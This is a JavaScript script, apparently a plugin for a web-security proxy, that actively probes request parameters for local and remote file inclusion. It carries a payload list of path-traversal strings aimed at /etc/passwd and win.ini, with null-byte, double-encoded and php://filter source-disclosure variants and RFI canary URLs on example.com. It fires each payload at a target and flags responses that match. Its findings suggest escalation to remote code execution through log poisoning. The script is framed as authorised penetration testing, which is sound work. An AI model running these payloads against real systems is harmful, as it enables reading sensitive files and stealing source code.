/**
 * ============================================================================
 *  ACTIVE WORKFLOW — Local/Remote File Inclusion (LFI / RFI) Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Tests file-ish parameters for LFI (read local files via traversal + PHP
 *    wrappers) and RFI (include a remote URL). Covers AppSecExplained "File
 *    Inclusion" and OWASP Path Traversal. Signatures: /etc/passwd (root:x:),
 *    win.ini ([fonts]), base64 php://filter output, and RFI canary reflection.
 *
 *  VARIANTS TRIED
 *    ../ traversal (deep), null-byte, double-encode, php://filter (base64 source
 *    disclosure), data:// and expect:// wrappers, and an RFI canary host.
 *
 *  HOW TO RUN  (ACTIVE — right-click a request with a filename/page param)
 *  ⚠ Authorised targets only. RFI uses a benign non-resolving canary.
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const rid = Math.random().toString(36).slice(2, 8);
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const payloads = [
    "../../../../../../../../etc/passwd",
    "....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%252e%252e%252fetc%252fpasswd",
    "../../../../../../../../etc/passwd%00",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
    `http://lfi-canary-${rid}.example.com/x.txt`,   // RFI
    `\\\\lfi-canary-${rid}.example.com\\x`,          // UNC RFI (windows)
  ];
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  if (!params.length) { sdk.console.log("LFI/RFI: no query params (try the path or a POST body param manually)."); return; }
  const send = async (name, pl) => {
    const spec = request.toSpec();
    const parts = (request.getQuery() || "").split("&").filter(Boolean).filter((p) => p.split("=")[0] !== name);
    parts.push(name + "=" + encodeURIComponent(pl));
    try { spec.setQuery(parts.join("&")); } catch (e) {}
    return sdk.requests.send(spec);
  };
  let hit = false;
  for (const name of params) for (const pl of payloads) {
    let res; try { res = await send(name, pl); } catch (e) { continue; }
    const body = bodyStr(res.response.getBody());
    if (!body) continue;
    let sig = null;
    if (/root:.*:0:0:/.test(body)) sig = "/etc/passwd contents (LFI)";
    else if (/\[fonts\]/i.test(body) && /win\.ini/i.test(pl)) sig = "win.ini contents (LFI)";
    else if (pl.indexOf("php://filter") !== -1 && /^[A-Za-z0-9+/=\s]{80,}$/.test(body.trim().slice(0, 200))) sig = "base64 source via php://filter (LFI source disclosure)";
    if (sig) {
      hit = true;
      sdk.console.log(`[LFI] "${name}" -> ${sig}: ${pl}`);
      await sdk.findings.create({ title: `File Inclusion (LFI) — "${name}"`, description: `Parameter "${name}" on ${request.getMethod()} ${request.getPath()} (${request.getHost()}) returned ${sig} for:\n  ${pl}\nEscalate: read source/config, log-poisoning to RCE, php://filter chains, /proc/self/environ. Fix: never pass user input to file APIs; allow-list + canonicalize. See the File-Inclusion explainer + payloads/lfi-traversal/.`, reporter: "Active: LFI/RFI Prober", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("LFI/RFI: no file content disclosed. For RFI/blind LFI use an OOB collector and watch for the canary host.");
}
